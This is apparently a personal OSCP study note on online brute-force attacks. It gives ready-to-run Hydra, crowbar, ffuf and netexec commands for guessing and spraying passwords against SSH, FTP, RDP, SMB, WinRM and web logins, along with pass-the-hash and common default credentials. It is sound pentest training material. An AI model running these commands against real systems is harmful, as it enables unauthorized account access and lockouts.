---
tags: [oscp, password-attacks, online, hydra, brute-force]
aliases: [Online Brute Force, Hydra, Network Login Attacks]
---

# 🌐 Network Service Attacks (Online Brute Force)

Back to [[00 - Password Attacks MOC]]

Guessing credentials **against a live service**. Loud, slow, risks lockout — enumerate first, keep lists small and targeted.

> [!warning] Before you brute force
> - Confirm a **valid username** first (enum, error messages) so you only vary the password.
> - Watch for **account lockout** (especially AD / web apps). Prefer **password spraying** (one password × many users) over hammering one account.
> - Throttle threads if the service is fragile (`-t`).

## 🔧 Hydra — the workhorse

General form:
```bash
hydra -l <user> -P <wordlist> <target> <service>
hydra -L <userlist> -P <wordlist> <target> <service>
```
Key flags: `-l` single user · `-L` user list · `-p` single pass · `-P` pass list · `-t` tasks/threads · `-f` stop on first hit · `-V` verbose (show each try) · `-s` custom port.

### SSH
```bash
hydra -l root -P rockyou.txt ssh://10.10.10.10
hydra -L users.txt -P rockyou.txt -t 4 ssh://10.10.10.10 -f
```
> [!note] SSH is slow — keep `-t` low (≤4) or it drops connections. Try discovered creds manually first.

### FTP
```bash
hydra -l admin -P rockyou.txt ftp://10.10.10.10
```

### RDP
```bash
hydra -l administrator -P pass.txt rdp://10.10.10.10
# (crowbar is an alternative for RDP)
crowbar -b rdp -s 10.10.10.10/32 -u admin -C pass.txt
```

### SMB
```bash
hydra -l administrator -P pass.txt smb://10.10.10.10
# nxc (netexec) is usually better for SMB — see below
```

## 🌍 HTTP login forms

The tricky part is building the request string. Identify method (GET/POST), parameter names, and the **failure string**.

### HTTP POST form
```bash
hydra -l admin -P rockyou.txt 10.10.10.10 http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=Invalid credentials"
```
Breakdown:
- `/login.php` → path
- `username=^USER^&password=^PASS^` → POST body, `^USER^`/`^PASS^` are placeholders
- `F=Invalid credentials` → **failure** condition (string shown on bad login)
- Alternatively use `S=` to match a **success** string

> [!tip] Find the parameters
> Use Burp Suite (intercept the login) or browser DevTools → Network tab to read the exact field names, path, and the message on failed login. Copy them verbatim.

### HTTP GET form
```bash
hydra -l admin -P rockyou.txt 10.10.10.10 http-get-form \
  "/login:user=^USER^&pass=^PASS^:F=incorrect"
```

### HTTP Basic Auth
```bash
hydra -l admin -P rockyou.txt 10.10.10.10 http-get /protected/
```

### Handling CSRF tokens / cookies
Hydra struggles with per-request CSRF tokens. When that happens, use **Burp Intruder**, **wfuzz**, or **ffuf** which can grab a fresh token each request.
```bash
ffuf -w rockyou.txt -X POST -d 'user=admin&pass=FUZZ' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -u http://10.10.10.10/login -fc 200
# -fc/-fs/-mr to filter by code/size/regex
```

## 🔁 netexec (nxc / formerly CrackMapExec) — spraying AD services

The go-to for SMB/WinRM/RDP/MSSQL credential testing and **password spraying**.
```bash
# Validate a credential across hosts
nxc smb 10.10.10.0/24 -u admin -p 'Password1!'

# Spray ONE password across many users (lockout-safe)
nxc smb 10.10.10.10 -u users.txt -p 'Winter2024!' --continue-on-success

# Test a password list for one user
nxc winrm 10.10.10.10 -u admin -p pass.txt

# Pass-the-hash (see [[05 - Windows Credentials and Hashes]])
nxc smb 10.10.10.10 -u admin -H <NTLM_hash>
```
`(Pwn3d!)` in the output = creds work **and** you have admin/exec rights.

## Other tools (know they exist)

| Tool | Niche |
|------|-------|
| `medusa` | Alternative to hydra, similar syntax |
| `patator` | Flexible, great when hydra's HTTP module fails |
| `crowbar` | RDP, OpenVPN, SSH-key brute force |

## Default & reused credentials — try these FIRST

> [!tip] Faster than any brute force
> - `admin:admin`, `root:root`, `administrator:<blank>`, `tomcat:tomcat`, `admin:password`
> - Product defaults (search the exact app + "default credentials")
> - **Any password you already looted** — reuse across every service (see [[99 - Password Attacks Playbook]])

Next → captured a hash instead of needing live guessing? Go offline: [[04 - Cracking with Hashcat and John]].
